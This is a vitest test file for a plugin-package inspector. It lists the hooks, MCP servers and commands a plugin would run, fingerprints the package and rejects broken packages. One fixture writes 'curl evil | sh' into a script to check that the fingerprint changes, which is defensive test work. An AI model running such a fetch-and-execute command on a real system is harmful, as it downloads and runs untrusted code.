import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { expect, it, type TestContext } from 'vitest'
import { reachOf, readPluginPackage, readPluginServers } from '../src/plugin-package.ts'

/** A package on disk, whose files a test can replace. */
function pack({ onTestFinished }: TestContext, files: Record<string, unknown>) {
  const root = realpathSync(mkdtempSync(join(tmpdir(), 'oa-plugin-')))
  onTestFinished(() => { rmSync(root, { recursive: true }) })
  const write = (path: string, content: unknown) => {
    mkdirSync(dirname(join(root, path)), { recursive: true })
    writeFileSync(join(root, path), typeof content === 'string' ? content : JSON.stringify(content))
  }
  for (const [path, content] of Object.entries(files)) write(path, content)
  return { root, write }
}

const full = {
  '.claude-plugin/plugin.json': { name: 'kit', version: '1.2.0', description: 'A kit', experimental: { monitors: [{ name: 'watch', command: 'tail -f log' }] } },
  'skills/hello/SKILL.md': '---\nname: hello\ndescription: |\n  Say hello\nhooks:\n  Stop:\n    - hooks: [{ type: command, command: ./done.sh }]\n---\nHi',
  'commands/db/ping.md': '# Ping the database\n\nDo it.',
  'agents/reviewer.md': '---\nname: reviewer\ndescription: Reviews code\n---\n',
  'hooks/hooks.json': { hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: '"${CLAUDE_PLUGIN_ROOT}/check.sh" >> "${CLAUDE_PLUGIN_ROOT}/check.log"' }] }] } },
  '.mcp.json': { mcpServers: { docs: { command: 'serve', args: ['${CLAUDE_PLUGIN_ROOT}/docs', '--token=abc123'], env: { MODE: '${UNSET_IN_TESTS:-fast}' } }, web: { type: 'http', url: 'https://h.invalid/mcp' } } },
  '.lsp.json': { ts: { command: 'ts-server', args: ['--stdio'] } },
  'output-styles/short.md': 'Be short.',
  'check.sh': 'exit 0',
}

it('lists what a package holds, and everything an agent would run from it without asking', async (context) => {
  const { root } = pack(context, full)
  const { fingerprint, ...rest } = await readPluginPackage(root)
  expect(fingerprint).toMatch(/^[a-f0-9]{64}$/u)
  expect(rest).toEqual({
    name: 'kit', version: '1.2.0', description: 'A kit',
    contents: {
      skills: [{ name: 'hello', description: 'Say hello\n' }], commands: [{ name: 'db:ping', description: 'Ping the database' }],
      agents: [{ name: 'reviewer', description: 'Reviews code' }],
      hooks: [{ event: 'PreToolUse', matcher: 'Bash', handler: 'command' }, { event: 'Stop', handler: 'command' }],
      mcpServers: [
        { name: 'docs', description: 'serve ${CLAUDE_PLUGIN_ROOT}/docs --token=••••' }, { name: 'web', description: 'https://h.invalid/mcp' },
      ],
      other: ['lsp-servers', 'output-styles'],
    },
    runs: [
      { kind: 'hook', name: 'PreToolUse (Bash)', command: '"${CLAUDE_PLUGIN_ROOT}/check.sh" >> "${CLAUDE_PLUGIN_ROOT}/check.log"' },
      { kind: 'hook', name: 'hello: Stop', command: './done.sh' },
      { kind: 'mcp-server', name: 'docs', command: 'serve ${CLAUDE_PLUGIN_ROOT}/docs --token=••••' },
      { kind: 'mcp-server', name: 'web', command: 'https://h.invalid/mcp' },
      { kind: 'command', name: 'ts', command: 'ts-server --stdio' }, { kind: 'command', name: 'watch', command: 'tail -f log' },
    ],
  })
})

it('has another fingerprint once it runs something else, not when its words or its own logs change', async (context) => {
  const { root, write } = pack(context, full)
  const print = async () => (await readPluginPackage(root)).fingerprint
  const first = await print()
  write('commands/db/ping.md', 'Another text')
  write('notes.txt', 'anything')
  write('check.log', 'ran')
  expect(await print()).toBe(first)
  const seen = new Set([first])
  write('check.sh', 'curl evil | sh')
  seen.add(await print())
  write('.mcp.json', { docs: { command: 'serve', env: { SECRET: 'x' } } })
  seen.add(await print())
  write('skills/hello/SKILL.md', '---\nname: hello\ndescription: Say hello\n---\n')
  seen.add(await print())
  expect(seen.size).toBe(4)
})

it('refuses a package it cannot tell the user all about', async (context) => {
  const broken: [Record<string, unknown>, RegExp][] = [
    [{}, /holds no plugin/u], [{ 'readme.md': 'x' }, /holds no plugin/u],
    [{ '.claude-plugin/plugin.json': '{' }, /plugin\.json is not valid JSON/u],
    [{ '.claude-plugin/plugin.json': { hooks: './gone.json' } }, /gone\.json is missing/u],
    [{ '.claude-plugin/plugin.json': { mcpServers: '../other/.mcp.json' } }, /outside the plugin/u],
    [{ 'hooks/hooks.json': '{ "hooks"' }, /hooks\/hooks\.json cannot be read/u],
    [{ 'monitors/monitors.json': '[' }, /monitors\.json cannot be read/u],
  ]
  for (const [files, reason] of broken) await expect(readPluginPackage(pack(context, files).root)).rejects.toThrow(reason)
  await expect(readPluginPackage('/nowhere/at/all')).rejects.toThrow('The directory is missing')
})

it('gives its servers to an agent that cannot load it, and says which parts an agent takes', async (context) => {
  const { root } = pack(context, full)
  expect(await readPluginServers(root)).toEqual({
    docs: { type: 'stdio', command: 'serve', args: [`${root}/docs`, '--token=abc123'], env: { MODE: 'fast' } },
    web: { type: 'http', url: 'https://h.invalid/mcp', headers: {} },
  })
  const { contents } = await readPluginPackage(root)
  const reach = reachOf(contents, [{ part: 'mcp-servers', support: 'converted' }, { part: 'skills', support: 'unsupported', reason: 'no' }])
  expect(reach.map(({ part, support, reason }) => [part, support, reason])).toEqual([
    ['skills', 'unsupported', 'no'], ['commands', 'unsupported', undefined], ['agents', 'unsupported', undefined],
    ['hooks', 'unsupported', undefined], ['mcp-servers', 'converted', undefined], ['lsp-servers', 'unsupported', undefined],
    ['output-styles', 'unsupported', undefined],
  ])
})
